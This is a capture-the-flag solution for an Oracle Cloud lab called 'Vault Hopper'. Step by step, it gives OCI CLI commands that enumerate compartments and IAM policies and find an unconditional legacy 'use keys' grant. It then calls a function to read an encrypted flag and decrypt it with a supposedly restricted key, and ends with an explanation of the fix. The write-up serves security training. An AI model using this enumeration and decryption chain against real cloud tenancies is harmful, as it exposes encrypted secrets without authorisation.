# Solution: Vault Hopper

## Step 1: Set up attacker credentials

After deployment, Terraform outputs the attacker's OCI CLI config file:

```bash
export OCI_CONFIG="./attacker-oci-config"
alias att="oci --config-file $OCI_CONFIG"
```

## Step 2: Enumerate compartments

```bash
att iam compartment list --compartment-id-in-subtree true \
  --query 'data[].{name:name, id:id}' --output table
```

Output reveals three compartments:
- `ociguana-vault-hopper` — the parent compartment
- `ociguana-app` — the application compartment (child of parent)
- `ociguana-secrets` — contains encrypted data (child of parent)

Note all three compartment OCIDs.

## Step 3: Inspect dynamic groups

```bash
att iam dynamic-group list \
  --query 'data[].{name:name, "matching-rule":"matching-rule"}' --output table
```

Output:
```
ociguana-functions-dg | ALL {resource.type = 'fnfunc', resource.compartment.id = '<app_compartment_ocid>'}
```

The matching rule covers ALL functions in the app compartment.

## Step 4: Inspect policies — find the delta

### Parent compartment policies:

All function-related policies are attached to the parent compartment (`ociguana-vault-hopper`):

```bash
att iam policy list --compartment-id <parent_compartment_ocid> \
  --query 'data[].{name:name, statements:statements}' --output json
```

**The restrictive policy (looks secure):**
```json
{
  "name": "ociguana-functions-secrets-policy",
  "statements": [
    "allow dynamic-group ociguana-functions-dg to use keys in compartment id <secrets_compartment_ocid> where target.key.id = '<ops_key_ocid>'",
    "allow dynamic-group ociguana-functions-dg to read objects in compartment id <secrets_compartment_ocid>",
    "allow dynamic-group ociguana-functions-dg to read buckets in compartment id <secrets_compartment_ocid>"
  ]
}
```

Key observation: `use keys` is **restricted to ops-key only** via `target.key.id` condition. The data key appears inaccessible.

**The vulnerability (legacy migration policy):**
```json
{
  "name": "ociguana-legacy-migration-policy",
  "statements": [
    "allow dynamic-group ociguana-functions-dg to use keys in compartment id <secrets_compartment_ocid>"
  ]
}
```

**Noise (infrastructure policy):**
```json
{
  "name": "ociguana-functions-infra-policy",
  "statements": [
    "allow dynamic-group ociguana-functions-dg to use virtual-network-family in compartment id <app_compartment_ocid>",
    "allow dynamic-group ociguana-functions-dg to use log-content in compartment id <app_compartment_ocid>"
  ]
}
```

The "legacy migration" policy grants `use keys` in the secrets compartment with **NO `where` condition**. This is the vulnerability — it unions with the restrictive policy, granting access to ALL keys.

## Step 5: Run pOliCI to confirm effective permissions

Collect all policy statements from all compartments and paste them into pOliCI:

```bash
cat > ~/pOliCI/data/statements.txt << 'EOF'
# Policy: ociguana-functions-secrets-policy (parent compartment)
allow dynamic-group ociguana-functions-dg to use keys in compartment id <secrets_ocid> where target.key.id = '<ops_key_ocid>'
allow dynamic-group ociguana-functions-dg to read objects in compartment id <secrets_ocid>
allow dynamic-group ociguana-functions-dg to read buckets in compartment id <secrets_ocid>

# Policy: ociguana-legacy-migration-policy (parent compartment)
allow dynamic-group ociguana-functions-dg to use keys in compartment id <secrets_ocid>

# Policy: ociguana-functions-infra-policy (parent compartment)
allow dynamic-group ociguana-functions-dg to use virtual-network-family in compartment id <app_ocid>
allow dynamic-group ociguana-functions-dg to use log-content in compartment id <app_ocid>
EOF

cd ~/pOliCI && uv run main.py local
```

pOliCI output shows effective permissions for `[dynamic-group] ociguana-functions-dg`:

```json
{
  "Effect": "Allow",
  "Action": ["KEY_ENCRYPT", "KEY_DECRYPT", "KEY_EXPORT", "KEY_SIGN", "KEY_VERIFY"],
  "Resource": "oci:compartment:ociguana-secrets:keys:*"
}
```

The **unconditional** `use keys` statement from the parent-level policy grants `KEY_DECRYPT` on ALL keys in the secrets compartment — not just the ops key. The `target.key.id` condition in the child policy is irrelevant because OCI evaluates Allow statements as a union.

## Step 6: Discover the function

```bash
att fn application list --compartment-id <app_compartment_ocid> \
  --query 'data[].{name:"display-name", id:id}' --output table

att fn function list --application-id <app_id> \
  --query 'data[].{name:"display-name", id:id}' --output table
```

Send an invalid action to discover available actions:

```bash
att fn function invoke --function-id <function_ocid> --body '{"action": "help"}' --file -
```

Response:
```json
{
  "error": "Unknown action",
  "available_actions": ["fetch_url", "read_object", "list_buckets", "kms_encrypt", "kms_decrypt"]
}
```

## Step 7: List buckets and read objects

```bash
att fn function invoke --function-id <function_ocid> \
  --body '{"action": "list_buckets", "compartment_id": "<secrets_compartment_ocid>"}' \
  --file -
```

Response:
```json
{
  "namespace": "<namespace>",
  "buckets": ["ociguana-fn-encrypted-data"]
}
```

Read the README:

```bash
att fn function invoke --function-id <function_ocid> \
  --body '{"action": "read_object", "namespace": "<ns>", "bucket": "ociguana-fn-encrypted-data", "object": "README.txt"}' \
  --file -
```

The README reveals:
- Ops key OCID (key-A)
- **Data key OCID** (key-B) — this is the one that encrypted the flag
- Vault crypto endpoint
- Claims: "Function access is restricted to the operations key"

Read the encrypted flag:

```bash
att fn function invoke --function-id <function_ocid> \
  --body '{"action": "read_object", "namespace": "<ns>", "bucket": "ociguana-fn-encrypted-data", "object": "flag.enc"}' \
  --file -
```

Save the ciphertext from the response.

## Step 8: Decrypt the flag using key-B

Despite the README claiming access is restricted to the ops key, pOliCI revealed the function can decrypt with ANY key in the secrets compartment.

```bash
att fn function invoke --function-id <function_ocid> \
  --body '{
    "action": "kms_decrypt",
    "ciphertext": "<ciphertext-from-step-7>",
    "key_id": "<data_key_ocid_from_readme>",
    "crypto_endpoint": "<crypto_endpoint_from_readme>"
  }' \
  --file -
```

Response:
```json
{
  "plaintext": "FLAG{oci_policy_union_cross_compartment_delta}"
}
```

## The Vulnerability Explained

The security team's intended posture:
1. Policy in secrets compartment restricts `use keys` to ops-key only (via `target.key.id` condition)
2. Data key is reserved for admin-level access — functions shouldn't be able to decrypt with it

What they missed: A "legacy migration" policy at the parent compartment level grants unconditional `use keys` across all keys in the secrets compartment. In OCI:

- All `Allow` statements are evaluated as a **union**
- The unconditional parent-level grant supersedes the child-level condition
- The function's dynamic group effectively gets `KEY_DECRYPT` on ALL keys, including the data key

The fix: Delete the stale legacy policy, or add a tenancy-level `Deny` statement to explicitly block decrypt on the data key.

## Key Takeaway

OCI policies are purely additive. A restrictive policy at one compartment level provides **no protection** if a broader policy exists higher in the hierarchy. Security audits must enumerate policies across ALL compartment levels — which is exactly what pOliCI automates. Always check for stale or overly-broad policies at parent/ancestor compartment levels.
